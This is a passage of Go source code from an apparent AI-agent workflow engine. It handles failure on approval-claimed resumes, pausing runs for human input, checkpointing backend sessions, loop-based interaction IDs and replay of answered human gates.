	e.evictRunSessions(rs.runID, loopErr)
	return loopErr
}

// failClaimedApproval is the failure writer of a run resumed on an approval
// claim: the run's own writers do not hold the claim, and only this one can
// write the failure without letting a superseding attempt's state go. It
// reads the run's spend-refusal latch first, as failRunErrWithCheckpoint
// does (withSpendRefusal): a failure the claimed re-invocation meets after a
// refused spend — the booking of its failed output, which latches the
// figure and fails the node with its own code — records the refusal,
// SPEND_REFUSED, never a code a resume re-drives. The store records
// AMBIGUOUS_EFFECT over it whenever the approved call ran without a durable
// continuation. The result is settled: no exit writes a second failure over
// it. A storage error is settled too: it goes back to the caller as it is,
// and no exit records the failure through the run's own writer in its place
// (settleSpendRefusal), which does not hold the claim.
func (e *Engine) failClaimedApproval(rs *runState, nodeID string, claim store.ToolApprovalClaim, cause error) error {
	cause = rs.withSpendRefusal(nodeID, cause)
	var rtErr *RuntimeError
	if errors.As(cause, &rtErr) {
		copy := *rtErr
		rtErr = &copy
	} else {
		rtErr = wrapNodeFailure(nodeID, cause.Error(), cause)
	}
	writeCtx, cancel := context.WithTimeout(context.WithoutCancel(rs.ctx), resumeParkWriteBudget)
	defer cancel()
	want, stop := recordedCode(rtErr, cause), error(nil)
	if rs.edgesPending && contextStopped(rs.ctx, cause) {
		// The node finished and the run stopped while its edges were chosen:
		// the record is the stop's, unless the approved call was dispatched.
		want, stop = claimedStop(rs.ctx, nodeID)
	}
	cp := buildCheckpoint(rs, nodeID)
	var code store.FailureCode
	var err error
	refused := false
	// Over pending edges a refused write is tried once more, as
	// recordContextStopPark: the cursor it leaves runs the finished node again.
	for range 2 {
		code, err = store.AsToolApprovalSpender(e.store).FailOwnedToolApproval(writeCtx, rs.runID, claim,
			cp, e.recordedFailureText(rtErr.Message), want)
		if err == nil || !rs.edgesPending || terminationRefusal(err) {
			break
		}
		refused = true
	}
	if refused && err == nil && code == "" {
		if cur := e.runAtPendingEdges(writeCtx, rs.runID, nodeID); cur != nil && cur.Status == store.RunStatusFailedResumable && cur.FailureCode == want {
			code = want
		}
	}
	if err != nil {
		return &terminationSettledError{cause: errors.Join(cause, fmt.Errorf("runtime: persist owned approval failure: %w", err)), owner: rs}
	}
	cancelled := code == store.FailureCancelled
	if cancelled {
		markCancelled := func() (bool, error) {
			return e.recordFailureStatusIf(writeCtx, rs.runID, store.RunStatusCancelled, "run cancelled", store.FailureCancelled, []store.RunStatus{store.RunStatusFailedResumable})
		}
		if cancelled, err = markCancelled(); err != nil && !terminationRefusal(err) {
			// Tried once more: the status a refused write leaves is a failure
			// nobody announced.
			cancelled, err = markCancelled()
		}
		if err != nil {
			return &terminationSettledError{cause: errors.Join(stop, fmt.Errorf("runtime: persist cancellation: %w", err)), owner: rs}
		}
	}
	if !cancelled && (code == "" || code == store.FailureCancelled) {
		// Another writer moved the run first. The publisher's cancel does, before
		// it reaches this engine; any other holds the run now.
		if errors.Is(stop, ErrRunCancelled) {
			cur, lerr := e.readOwnRun(writeCtx, rs.runID)
			cancelled = lerr == nil && cur != nil && cur.Status == store.RunStatusCancelled
		}
		if !cancelled {
			return fmt.Errorf("%w: approval failure lost its resume claim", ErrResumeSuperseded)
		}
	}
	if cancelled {
		e.announceLandedOutcome(rs.runID, e.outcomeEvent(writeCtx, rs.runID, store.EventRunCancelled, nodeID, map[string]any{"reason": "context cancelled"}))
		return &terminationSettledError{cause: stop, owner: rs}
	}
	if stop != nil && code == want {
		e.announceLandedOutcome(rs.runID,
			e.outcomeEvent(writeCtx, rs.runID, store.EventRunFailed, nodeID, stopEventData(cp, map[string]any{
				"error": e.recordedFailureText(rtErr.Message), "code": string(code), "resumable": true, "interrupted": code == store.FailureInterrupted,
			})),
			e.outcomeParkHook(writeCtx, code, stop, store.EventRunFailed),
		)
		return &terminationSettledError{cause: stop, owner: rs}
	}
	rtErr.Code = code
	e.announceLandedOutcome(rs.runID,
		e.outcomeEvent(writeCtx, rs.runID, store.EventRunFailed, nodeID, stopEventData(cp, map[string]any{
			"error": e.recordedFailureText(rtErr.Message), "code": string(code), "resumable": code != store.FailureAmbiguousEffect,
		})),
		e.outcomeParkHook(writeCtx, code, rtErr, store.EventRunFailed),
	)
	return &terminationSettledError{cause: rtErr, owner: rs}
}

// claimedStop is the outcome of ctx's stop, as handleContextDoneWithDetail
// records it: the code, and the error the engine returns for it.
func claimedStop(ctx context.Context, nodeID string) (store.FailureCode, error) {
	switch {
	case !errors.Is(ctx.Err(), context.Canceled):
		return ErrCodeTimeout, &RuntimeError{Code: ErrCodeTimeout, Message: fmt.Sprintf("timeout: %s", ctx.Err()), NodeID: nodeID}
	case errors.Is(context.Cause(ctx), ErrRunInterrupted):
		return store.FailureInterrupted, fmt.Errorf("%w: at node %s", ErrRunInterrupted, nodeID)
	}
	return store.FailureCancelled, fmt.Errorf("%w: interrupted at node %s", ErrRunCancelled, nodeID)
}

// interactionFields extracts InteractionFields from a node that supports them.
func interactionFields(node ir.Node) ir.InteractionFields {
	switch n := node.(type) {
	case *ir.AgentNode:
		return n.InteractionFields
	case *ir.JudgeNode:
		return n.InteractionFields
	case *ir.HumanNode:
		return n.InteractionFields
	default:
		return ir.InteractionFields{}
	}
}

// pauseForBackendInteraction creates an interaction record and pauses the
// workflow, saving the backend's session ID for re-invocation on resume.
//
// On an approval claim, a new question with no durable claw conversation to
// resume ends the run AMBIGUOUS_EFFECT through the claim's own writer
// (failClaimedApproval), which releases the claim: the run's own writers do
// not hold it, and the error must not reach the resume's exit unsettled,
// where a latched refusal would have the run's writer record it
// (settleSpendRefusal).
func (e *Engine) pauseForBackendInteraction(rs *runState, nodeID string, ni *model.ErrNeedsInteraction, claims ...*store.ToolApprovalClaim) error {
	var claim *store.ToolApprovalClaim
	if len(claims) != 0 {
		claim = claims[0]
		if ni.Backend != delegate.BackendClaw || len(ni.Conversation) == 0 {
			return e.failClaimedApproval(rs, nodeID, *claim, &RuntimeError{Code: ErrCodeAmbiguousEffect, NodeID: nodeID, Message: "approved invocation has no durable conversation to resume"})
		}
	}
	eventExtra := map[string]any{
		"source":  "delegate",
		"backend": ni.Backend,
	}
	pi := pauseInfo{
		BackendSessionID:          ni.SessionID,
		BackendSessionFingerprint: ni.SessionFingerprint,
		BackendName:               ni.Backend,
		BackendConversation:       ni.Conversation,
		BackendPermissionInput:    ni.PermissionInput,
		BackendPendingToolUseID:   ni.PendingToolUseID,
		BackendSessionStranded:    ni.SessionStranded,
		ApprovalClaim:             claim,
	}
	if ni.CommandNarrowing != nil {
		if raw, err := json.Marshal(ni.CommandNarrowing); err == nil {
			pi.BackendCommandNarrowing = raw
		}
	}
	if len(ni.SessionStateBlob) > 0 {
		ref := newSessionRef()
		if err := e.putSessionBlob(rs.ctx, rs.runID, ref, ni.SessionStateBlob); err != nil {
			if e.logger != nil {
				e.logger.Warn("persist: put pause blob: %v", err)
			}
		} else {
			pi.BackendSessionStateRef = ref
		}
		ni.SessionStateBlob = nil
	}
	oldPause := rs.pauseSessionRef
	rs.pauseSessionRef = pi.BackendSessionStateRef
	if _, isAwait := ni.Questions[delegate.AwaitPendingInteractionsKey]; isAwait {
		pi.Kind = store.InteractionKindAwait
		eventExtra["await"] = true
	}
	if err := e.doPause(rs, nodeID, ni.Questions, eventExtra, pi); err != nil {
		// PauseRun may have committed despite the error. Never delete the
		// new blob (ADR-089). Keep A and the previous pause blob.
		return err
	}
	if oldPause != "" && oldPause != rs.pauseSessionRef {
		e.deleteSessionBlob(rs.ctx, rs.runID, oldPause)
	}
	// A pause for a human is a supervised checkpoint: the node execution
	// resumed from it starts a tool-step budget of its own, charged only the
	// turns after the pause — as a cold resume, whose executor holds no
	// budget, already is.
	if b, ok := e.executor.(toolStepBudgetEnder); ok {
		b.EndToolStepBudget(rs.runID, nodeID)
	}
	return ErrRunPaused
}

// toolStepBudgetEnder is the optional interface ClawExecutor implements so
// a pause for a human ends the paused node execution's tool-step budget.
type toolStepBudgetEnder interface {
	EndToolStepBudget(runID, nodeID string)
}

// pauseInfo bundles the optional backend-side state captured at pause
// time. It travels into the checkpoint so resume can either re-invoke
// the backend with the original session ID (CLI backends) or replay the
// persisted conversation (claw).
type pauseInfo struct {
	ApprovalClaim    *store.ToolApprovalClaim
	BackendSessionID string
	// BackendSessionFingerprint is the provider fingerprint of
	// BackendSessionID: without it a `session: fork` resume is refused
	// the session the pause just recorded (shouldDropSessionFork drops a
	// fork of unknown provenance).
	BackendSessionFingerprint string
	BackendName               string
	BackendConversation       json.RawMessage
	BackendPermissionInput    json.RawMessage
	BackendPendingToolUseID   string
	// BackendCommandNarrowing is the marshalled delegate.CommandNarrowingState
	// the paused generation held (#1717): checkpointed beside the
	// conversation so the resumed generation re-pins the bound.
	BackendCommandNarrowing json.RawMessage
	// BackendSessionStranded is the sandbox-mirror stranding fact (#2461):
	// the checkpointed conversation is a stranded crossing's own turns, so
	// the crossing resumed from this pause keeps its captures out of the
	// session store.
	BackendSessionStranded bool
	BackendSessionStateRef string
	// Kind tags the written Interaction (store.InteractionKindAwait for
	// an await_answers tool escalation, "" for ordinary blocking pauses).
	Kind string
	// Turns carries the accumulated companion↔human dialogue for a review
	// gate (interaction: review). doPause stamps it onto the written
	// Interaction so the whole thread re-renders on resume. Nil for
	// ordinary single-shot human pauses.
	Turns []store.InteractionTurn
	// RecoveryPause marks a pause the recovery dispatcher wrote for a node
	// whose execution failed (RecoveryPauseForHuman). The node still owes
	// its work, so resume re-executes it instead of taking the answers as
	// its output. RecoveryCode is the classified failure (AUTH_FAILED, …).
	RecoveryPause bool
	RecoveryCode  ErrorCode
}

// drainOperatorMessagesForPause empties the run's operator-queued
// chat-message inbox at pause time — run-scoped messages plus the ones
// scoped to the PAUSING node, never a message tagged for another node
// (a supervisor's steering for `campaign` must not be folded into an
// unrelated human node's resume prompt) — and returns the texts in
// FIFO order. Used by the claude_code / codex pause path — those
// backends can't accept mid-session stdin, so the operator's intent
// rides on the resume system prompt. Each transition emits a
// user_message_delivered event through the engine's event observer
// so WS subscribers (the studio chatbox) update their badge.
//
// Side-effect: before returning, every SkillRef attached to a drained
// message is mirrored into the run's .claude/skills/ directory via
// MirrorSingleSkill. Sticky — the skill stays loaded for the rest of
// the run. Mirror failures log at warn level but don't block the
// drain (the agent will see the text without the skill in those
// cases; the operator surfaces the gap via the catalog endpoint).
func (e *Engine) drainOperatorMessagesForPause(ctx context.Context, runID, nodeID string) []string {
	msgs, _, _ := store.DrainPendingMessagesForNode(ctx, e.store, e.onEvent, runID, nodeID)
	if len(msgs) == 0 {
		return nil
	}
	// The attach path runs mid-run, OUTSIDE the run-start mirror sequence, so
	// it opens its own pass — from the SAME trust the sequence used, never
	// from nothing. A passless call answers untrusted (the refusal), and an
	// untrusted run's attach then refuses the write rather than routing it
	// through the checkout. A failure to open the handle fails closed the
	// same way: the text is delivered without the skill, and the warn names
	// the gap.
	var attachPass *mirrorPass
	if hasSkillRefs(msgs) {
		p, perr := newMirrorPass(e.workDir, e.trust)
		if perr != nil {
			if e.logger != nil {
				e.logger.Warn("queued-message skill mirror unavailable: open workspace handle: %v", perr)
			}
		} else {
			attachPass = p
			defer attachPass.Close()
		}
	}
	texts := make([]string, 0, len(msgs))
	for _, m := range msgs {
		texts = append(texts, m.Text)
		for _, ref := range m.SkillRefs {
			if attachPass == nil {
				break
			}
			if err := MirrorSingleSkill(e.workDir, e.bundle, ref, attachPass, e.logger); err != nil && e.logger != nil {
				e.logger.Warn("queued-message skill mirror failed: ref=%s err=%v", ref, err)
			}
		}
	}
	return texts
}

// hasSkillRefs reports whether any drained message carries a skill to mirror.
func hasSkillRefs(msgs []store.QueuedUserMessage) bool {
	for _, m := range msgs {
		if len(m.SkillRefs) > 0 {
			return true
		}
	}
	return false
}

// answersEventData is the human_answers_recorded payload: the answers
// scrubbed like a node's output, the interaction's id as is.
func answersEventData(scrub func(map[string]any) map[string]any, interactionID string, answers map[string]any) map[string]any {
	data := scrub(map[string]any{"answers": answers})
	data["interaction_id"] = interactionID
	return data
}

// pauseEventData is the human_input_requested payload — an observational
// sink, scrubbed whole like a node's output: the questions and the extras (a
// human node's rendered instructions). The interaction and the checkpoint
// keep the questions as they are: the run needs them.
func (e *Engine) pauseEventData(interactionID string, questions, extra map[string]any) map[string]any {
	data := map[string]any{"questions": questions}
	for k, v := range extra {
		data[k] = v
	}
	data = e.scrubForEvent(data)
	data["interaction_id"] = interactionID
	return data
}

// scrubForEvent scrubs event data that carries model- or operator-written
// text (a question, a router's reasoning, a review verdict, recorded answers)
// with the executor's SecretScrubber, when it has one — a copy: what the run
// keeps stays whole.
func (e *Engine) scrubForEvent(data map[string]any) map[string]any {
	if scrubber, ok := e.executor.(SecretScrubber); ok {
		return scrubber.ScrubOutput(data)
	}
	return data
}

// doPause is the unified implementation for pausing a run. It writes the
// interaction record, emits pause events, and saves the checkpoint.
func (e *Engine) doPause(rs *runState, nodeID string, questions map[string]any, eventExtra map[string]any, info pauseInfo) error {
	// A pause is a checkpoint a resume goes on from: a spend the run refused
	// to book ends the run instead, through the writer this pause's run
	// answers to — a claimed approval's own, or the run's.
	if stop := rs.spendRefusalStop(nodeID); stop != nil {
		if info.ApprovalClaim != nil {
			return e.failClaimedApproval(rs, nodeID, *info.ApprovalClaim, stop)
		}
		return e.failRunErrWithCheckpoint(rs, nodeID, stop)
	}
	// Record what the node leaves on disk BEFORE the run is persisted as
	// paused. A paused run is rewindable, and an agent that writes ten
	// files and then asks a question has left them there with nothing
	// recording that the run put them there — so a scoped rewind would
	// have to leave them, and the replayed node would meet its own
	// production. It also opens the pause interval, the one window in
	// which nothing of the run executes and a workspace change is
	// therefore demonstrably not the run's.
	//
	// Free when the node wrote nothing: the capture dedupes against an
	// identical parent, which is the ordinary case at a human gate.
	e.capturePauseBoundary(rs, nodeID)
	// Create one stable interaction per logical loop execution. A scalar
	// max(loop counters) is insufficient when a human node belongs to
	// multiple loops: {plan=2, kit=1} and {plan=2, kit=2} both collapse to
	// iteration 2 and the second pause overwrites the first interaction.
	interactionID := e.interactionIDForPause(rs.runID, nodeID, rs.loopCounters)
	if run := rs.delegateHandoffRun; run != nil && run.ResumePauseHandoff != nil {
		// The parked continuation is its own conversation: a handoff-scoped
		// pause must not collide with the node's first pause interaction.
		interactionID += "-" + run.ResumePauseHandoff.ID
	}
	if len(info.BackendPermissionInput) != 0 {
		// Each exact call needs a distinct approval, even when the same
		// node pauses again before leaving this execution.
		interactionID += "_approval_" + newSessionRef()
	}
	// Drain operator-queued chatbox messages and stamp them onto the
	// interaction questions under a reserved key. The resume path
	// reads the same key and folds the messages into the system
	// prompt so claude_code / codex (which can't accept mid-session
	// stdin) still see the operator's intent. claw drains the same
	// inbox between agent iterations (model.StoreInboxBinder), so on
	// most runs the queue is already empty by the time we land here.
	if queuedTexts := e.drainOperatorMessagesForPause(rs.ctx, rs.runID, nodeID); len(queuedTexts) > 0 {
		if questions == nil {
			questions = map[string]any{}
		}
		questions[delegate.QueuedOperatorMessagesKey] = queuedTexts
	}
	if len(info.BackendPermissionInput) != 0 {
		questions[permission.ApprovalInteractionKey] = interactionID
	}
	questions = rs.values.texts(questions)
	interaction := &store.Interaction{
		ID:          interactionID,
		RunID:       rs.runID,
		NodeID:      nodeID,
		Kind:        info.Kind,
		RequestedAt: time.Now().UTC(),
		Questions:   questions,
		Turns:       info.Turns,
	}
	if err := e.store.WriteInteraction(rs.ctx, interaction); err != nil {
		return fmt.Errorf("runtime: write interaction: %w", err)
	}

	// Atomically save checkpoint and set status to paused in a single write.
	cp := buildCheckpoint(rs, nodeID)
	// Whole milliseconds: what every store keeps, so the time a resume
	// reads back is the one the pause wrote.
	pausedAt := time.Now().UTC().Truncate(time.Millisecond)
	cp.PausedAt = &pausedAt
	cp.InteractionID = interactionID
	// Named from the pause on: a cancel of the paused run drops InteractionID.
	cp.VisitInteractionID = ""
	if info.BackendName == "" {
		cp.VisitInteractionID = interactionID
	}
	cp.InteractionQuestions = questions
	cp.BackendSessionID = info.BackendSessionID
	cp.BackendSessionFingerprint = info.BackendSessionFingerprint
	cp.BackendName = info.BackendName
	cp.BackendModelEffect = info.BackendName != "" && rs.modelEffectPending() && !info.RecoveryPause
	cp.BackendConversation = info.BackendConversation
	cp.BackendPermissionInput = info.BackendPermissionInput
	cp.BackendPendingToolUseID = info.BackendPendingToolUseID
	cp.BackendCommandNarrowing = info.BackendCommandNarrowing
	cp.BackendSessionStranded = info.BackendSessionStranded
	cp.BackendSessionStateRef = info.BackendSessionStateRef
	cp.RecoveryPause = info.RecoveryPause
	cp.RecoveryCode = string(info.RecoveryCode)
	// A recovery pause parks a node whose execution failed and holds no
	// conversation of its own: the node's restart pin rides it, so the
	// acknowledged re-execution replays the same fork point. Only the restart
	// pin: a delegate handoff's conversation awaits a call this pause does not
	// carry.
	if pin := rs.restartBackend; info.RecoveryPause && pin.nodeID == nodeID && len(info.BackendConversation) == 0 && info.BackendSessionID == "" {
		cp.BackendSessionID = pin.sessionID
		cp.BackendConversation = pin.conversation
		cp.BackendCommandNarrowing = pin.commandNarrowing
		cp.BackendSessionStranded = pin.sessionStranded
	}
	paused := false
	pauseCtx := checkpointOwnerContext(rs.ctx, rs.runID)
	if !info.RecoveryPause {
		pauseCtx = rs.modelContinuation(pauseCtx)
	}
	if run := rs.delegateHandoffRun; run != nil && run.ResumePauseHandoff != nil {
		bank := store.AsResumePauseHandoffStore(e.store)
		if bank == nil {
			return errors.New("runtime: store cannot replace a resume pause handoff")
		}
		changed, err := bank.ReplaceResumePauseHandoff(pauseCtx, rs.runID, run.ResumePauseHandoff.ID, cp)
		if err != nil {
			return modelContinuationError(pauseCtx, fmt.Errorf("runtime: replace resume pause handoff: %w", err))
		}
		if !changed {
			return store.ErrRunConflict
		}
		run.ResumePauseHandoff = nil
		rs.delegateHandoffCheckpoint = nil
		paused = true
	}
	if info.ApprovalClaim != nil {
		spender := store.AsToolApprovalSpender(e.store)
		won, err := spender.CommitToolApprovalContinuation(pauseCtx, rs.runID, *info.ApprovalClaim, cp)
		if err != nil {
			return modelContinuationError(pauseCtx, fmt.Errorf("runtime: commit approval pause: %w", err))
		}
		if !won {
			return fmt.Errorf("%w: approval pause lost its resume claim", ErrResumeSuperseded)
		}
		paused = true
	}
	if !paused {
		if err := e.store.PauseRun(pauseCtx, rs.runID, cp); err != nil {
			return modelContinuationError(pauseCtx, fmt.Errorf("runtime: pause run: %w", err))
		}
	}
	e.noteOwnPause(pauseCtx, rs.runID, cp)
	// This event opens the pause instance only after its status lands, so a
	// refused pause cannot announce an instance a resume may later claim.
	var pausedEvt *store.Event
	e.announceLandedOutcome(rs.runID,
		e.outcomeEvent(rs.ctx, rs.runID, store.EventHumanInputRequested, nodeID, e.pauseEventData(interactionID, questions, eventExtra)),
		outcomeAnnouncement{typ: store.EventRunPaused, kind: "event", send: func() error {
			var err error
			pausedEvt, err = e.emitPersisted(rs.ctx, rs.runID, store.EventRunPaused, nodeID, nil)
			return err
		}},
	)
	// Persisted: a warm-eligible pause's sandbox is offered to the warm
	// holder at the teardown that follows (ADR-183).
	e.notePause(rs, nodeID, interactionID, info, pausedEvt)
	return nil
}

// ---------------------------------------------------------------------------
// Loop helpers
// ---------------------------------------------------------------------------

// interactionIDForPause returns the durable ID for a human interaction.
//
// Nodes outside loops and the first (all-zero) execution keep the historical
// `<run>_<node>` ID. A node in exactly one active loop keeps the historical
// `<run>_<node>_<iteration>` form. When several loops contain the node, the
// complete, lexicographically stable iteration path is encoded as a
// filesystem-safe suffix. This mirrors execution-ID disambiguation while
// preserving existing IDs wherever the scalar counter was already unique.
func (e *Engine) interactionIDForPause(runID, nodeID string, loopCounters map[string]int) string {
	base := fmt.Sprintf("%s_%s", runID, nodeID)
	iteration := e.currentLoopIteration(nodeID, loopCounters)
	iterationPath := e.currentLoopIterationPath(nodeID, loopCounters)
	if iteration <= 0 || iterationPath == "" {
		return base
	}
	if !strings.Contains(iterationPath, ";") {
		return fmt.Sprintf("%s_%d", base, iteration)
	}
	encodedPath := base64.RawURLEncoding.EncodeToString([]byte(iterationPath))
	return fmt.Sprintf("%s_loops_%s", base, encodedPath)
}

// currentLoopIteration returns the current loop iteration for a node.
// If the node participates in multiple loops, returns the max counter.
// Returns 0 if the node is not in any loop.
func (e *Engine) currentLoopIteration(nodeID string, loopCounters map[string]int) int {
	maxIter := 0
	// Loop body membership is the authoritative signal — a node is "inside"
	// loop L iff it's reachable from L's entry within L.Body. The snapshot
	// reducer also consumes `iteration_path` (see currentLoopIterationPath
	// below) to disambiguate executions of the same node across nested
	// loops; this scalar `iteration` is retained for the studio's pip strip
	// + the legacy reducer fallback.
	for loopName, loop := range e.workflow.Loops {
		if loop == nil {
			continue
		}
		if !loop.Body[nodeID] {
			continue
		}
		if count, ok := loopCounters[loopName]; ok && count > maxIter {
			maxIter = count
		}
	}
	// Belt-and-suspenders: a node sitting exactly on a loop-bearing edge
	// (the loop's entry or back-edge endpoint) gets counted via the body
	// path above when the compiler marks it as such, but fall back to the
	// edge-endpoint scan for workflows whose Loop.Body is empty (older
	// IRs / hand-written test fixtures).
	for _, edge := range e.workflow.Edges {
		if edge.LoopName == "" {
			continue
		}
		if edge.From == nodeID || edge.To == nodeID {
			if count, ok := loopCounters[edge.LoopName]; ok && count > maxIter {
				maxIter = count
			}
		}
	}
	return maxIter
}

// currentLoopIterationPath returns a stable string encoding of the
// counters of EVERY loop currently containing nodeID. The snapshot
// reducers (backend + studio) use it to build a unique exec_id when a
// node sits in nested loops — observed live: validate_upgrade lives in
// fix_loop ⊂ package_loop ⊂ family_loop, and the single-int iteration
// scheme collapsed pkg N's attempt 0 and pkg N+1's attempt 0 onto the
// same exec because the family_loop counter dominated the max. Encoding
// `family=5,package=0,fix=3` gives each execution attempt a strictly
// unique identity regardless of which loop's counter happens to win.
//
// The encoding is `<loopName>=<count>` segments joined by `;` in
// LEXICOGRAPHIC loop-name order so the same {loops × counters} set
// always renders to the same string (stable across runs, replay-safe).
// Empty string when the node is in zero loops — reducers fall back to
// the scalar `iteration` field.
//
// Edge endpoint membership is also honoured here for the same belt-
// and-suspenders reason as currentLoopIteration: a workflow whose
// Loop.Body is empty (older IRs / hand-written fixtures) still gets a
// usable path keyed on the loop-bearing edges the node touches.
func (e *Engine) currentLoopIterationPath(nodeID string, loopCounters map[string]int) string {
	memberOf := make(map[string]struct{})
	for loopName, loop := range e.workflow.Loops {
		if loop == nil {
			continue
		}
		if loop.Body[nodeID] {
			memberOf[loopName] = struct{}{}
		}
	}
	for _, edge := range e.workflow.Edges {
		if edge.LoopName == "" {
			continue
		}
		if edge.From == nodeID || edge.To == nodeID {
			memberOf[edge.LoopName] = struct{}{}
		}
	}
	if len(memberOf) == 0 {
		return ""
	}
	names := make([]string, 0, len(memberOf))
	for n := range memberOf {
		names = append(names, n)
	}
	sort.Strings(names)
	parts := make([]string, 0, len(names))
	for _, n := range names {
		parts = append(parts, fmt.Sprintf("%s=%d", n, loopCounters[n]))
	}
	return strings.Join(parts, ";")
}

// ctxWithIteration wraps ctx with the current loop iteration for nodeID
// so the executor can stamp Task.Iteration and downstream backends can
// tag their log output as [NodeID#iter/...].
func (e *Engine) ctxWithIteration(ctx context.Context, nodeID string, loopCounters map[string]int) context.Context {
	return model.WithLoopIteration(ctx, e.currentLoopIteration(nodeID, loopCounters))
}

// answeredHumanGateReplay decides whether a failed_resumable /
// cancelled / paused_operator / queued run whose checkpoint anchors on
// a HUMAN node should REPLAY the already-recorded answers instead of
// re-executing the node: the store carries a non-retired ANSWERED
// blocking-pause interaction for THIS iteration of the node, and that
// answer is not stale (the run has not been rewound since it was
// recorded).
//
// This is a PREDICATE only — it performs no transition of its own.
// When it returns true the caller restores the pause pointer off
// r.Checkpoint and routes through resumeFromPauseWithHostInputs, so
// the ENTIRE transition (recordHumanAnswers + human_answers_recorded,
// outputs seeding, materializeHumanArtifact + node_finished, the
// markPreNodeBoundary parked-window close, claimForResume, edge
// selection) is THE pause path's own code. The gate's round-2 HIGH
// (R62a836) landed precisely because a first cut duplicated that
// sequence and drifted; reuse is the fix — there is no second
// mechanism to drift.
//
// The interaction is matched by EXACT ID (interactionIDForPause with
// the checkpoint's loop counters): in a loop each iteration writes a
// distinct interaction, and matching by node alone would reuse an
// older iteration's answer. Freshness rides Run.LastRewindAt — a
// rewind stamps it, and an interaction answered at or before that
// stamp belongs to the execution the rewind replaced (gate finding
// Rac891d); rewind's RetireInteractions(includeBlocking=true) is the
// sibling refusal.
//
// A non-empty callerAnswers map (an explicit `--answer` on the failed
// resume, gate finding R60aa7e) wins over the stored one and is what
// recordHumanAnswers writes back — so the correction is persisted
// through the SAME write + `human_answers_recorded` event the pause
// path uses.
func (e *Engine) answeredHumanGateReplay(ctx context.Context, r *store.Run, callerAnswers map[string]any) (map[string]any, bool) {
	if e == nil || r == nil || r.Checkpoint == nil {
		return nil, false
	}
	// The answer and its artifact are already durable: only selection remains,
	// unless the caller corrects the answer.
	if r.Checkpoint.EdgesPending && len(callerAnswers) == 0 {
		return nil, false
	}
	restartNodeID := r.Checkpoint.NodeID
	if restartNodeID == "" {
		return nil, false
	}
	node, ok := e.workflow.Nodes[restartNodeID]
	if !ok {
		return nil, false
	}
	hn, ok := node.(*ir.HumanNode)
	if !ok {
		return nil, false
	}
	// Only the default blocking-pause interaction is safe to replay.
	// Review / LLM interactions carry additional protocol state (turns, agent
	// verdicts) that a stored answers map cannot represent; their own resume
	// paths handle them. An llm_or_human gate its human answered is past its
	// model half: that answer is the node's output, as a plain gate's is.
	if hn.Interaction != ir.InteractionHuman && hn.Interaction != ir.InteractionNone && hn.Interaction != ir.InteractionLLMOrHuman {
		return nil, false
	}
	expectedID := e.interactionIDForPause(r.ID, restartNodeID, r.Checkpoint.LoopCounters)
	in, loadErr := e.store.LoadInteraction(ctx, r.ID, expectedID)
	if loadErr != nil || in == nil {
		return nil, false
	}
	if in.NodeID != restartNodeID || in.RetiredAt != nil || in.AnsweredAt == nil {
		return nil, false
	}
	if in.Kind != "" {
		return nil, false
	}
	if len(in.Answers) == 0 {
		return nil, false
	}
	// A gate the run came back to — the next element of a foreach, a cycle no
	// loop's body covers — finds the interaction of an earlier visit under the
	// same ID: that answer decided another crossing, and this one is asked.
	if gateInteraction(r.Checkpoint) != expectedID {
		return nil, false
	}
	// A delivery carries its answers again when it is made again: the gate they
	// finished is not finished a second time.
	if r.Checkpoint.EdgesPending && e.repeatsAnswers(ctx, r.ID, restartNodeID, callerAnswers, in.Answers) {
		return nil, false
	}
	// Freshness: an interaction answered at or before the last rewind
	// belongs to the execution the rewind replaced. Reusing it would
	// re-decide the very gate the operator rewound to reconsider.
	if r.LastRewindAt != nil && !in.AnsweredAt.After(*r.LastRewindAt) {
		return nil, false
	}
	// A rewind older than the stamp — a pre-LastRewindAt binary — left
	// neither the timestamp nor a retired interaction; the run_rewound
	// event in the append-only timeline is the only witness it left.
	// Any rewind AFTER the answer refuses the replay, so an operator
	// resuming a run rewound by an older engine is re-asked instead of
	// silently continuing on the decision they rewound to reconsider.
	if r.LastRewindAt == nil {
		rewoundAfter, err := e.rewoundAfterAnswer(ctx, r.ID, *in.AnsweredAt)
		if err != nil {
			if e.logger != nil {
				e.logger.Warn("runtime: run %q: cannot read the timeline for a rewind marker (%v); re-asking the human gate", r.ID, err)
			}
			return nil, false
		}
		if rewoundAfter {
			return nil, false
		}
	}
	// Restore the pause pointer off the checkpoint so the pause path's
	// claimForResume → consumePausePointer pair works unchanged: the
	// first attempt consumed it when it claimed the run, and the
	// pointer is what makes this a REPLAY of that pause rather than a
	// fresh ask.
	r.Checkpoint.InteractionID = expectedID
	if len(callerAnswers) > 0 {
		// recordHumanAnswers writes non-empty answers over the stored
		// ones (its empty-guard only protects a fresh interaction from
		// an empty map) and emits human_answers_recorded — the
		// correction rides the pause path's own audit trail.
		return cloneResumeInputs(callerAnswers), true
	}
	return cloneResumeInputs(in.Answers), true
}

// gateVisit names a gate and the interaction its current visit asked with.
type gateVisit struct{ nodeID, interactionID string }

// gateInteraction is the interaction the visit cp stands on asked its human
// with: pending on cp or, once a resume took the pause up, kept beside the
// consumed pointer. Empty when that visit asked nothing yet, or when the pause
// was an agent's own question, whose answer is no gate's output.
func gateInteraction(cp *store.Checkpoint) string {
	if cp.InteractionID != "" && cp.BackendName == "" {
		return cp.InteractionID
	}
	return cp.VisitInteractionID
}

// repeatsAnswers reports whether given, read as the gate's schema reads an
// answer, is the answer the gate recorded.
func (e *Engine) repeatsAnswers(ctx context.Context, runID, gate string, given, recorded map[string]any) bool {
	read, err := e.coerceAnswersToSchema(ctx, runID, gate, cloneResumeInputs(given))
	if err != nil {
		return false
	}
	a, aerr := comparableAnswers(read)
	b, berr := comparableAnswers(recorded)
	return aerr == nil && berr == nil && bytes.Equal(a, b)
}

// comparableAnswers is answers in the JSON an interaction reads them back from
// — a stored number or string does not come back as it was given — without the
// path the recording engine gave each uploaded file, which no delivery carries.
func comparableAnswers(answers map[string]any) ([]byte, error) {
	data, err := json.Marshal(answers)
	if err != nil {
		return nil, err
	}
	var stored map[string]any
	if err := json.Unmarshal(data, &stored); err != nil {
		return nil, err
	}
	forEachAnswerFile(stored, func(file map[string]any) { delete(file, "path") })
	return json.Marshal(stored)
}

// gateReplayAllowed reports whether the caller's resume contract permits
// the gate-replay status flip. A durable mission resume narrows its claim
// CAS to one exact source status (expectedResumeStatus); any non-empty
// expectedResumeStatus therefore refuses the flip outright. The arms that
// consult this predicate always hold a run whose CURRENT status differs
// from the narrowed one, so flipping into the expected status would
// MANUFACTURE it rather than observe it — laundering a cancelled or
// otherwise-moved run into a claim the CAS should reject (R132d97).
// Missions whose narrowed status IS paused_waiting_human reach the
// paused_waiting_human arm directly, where the wedged-recovery consult
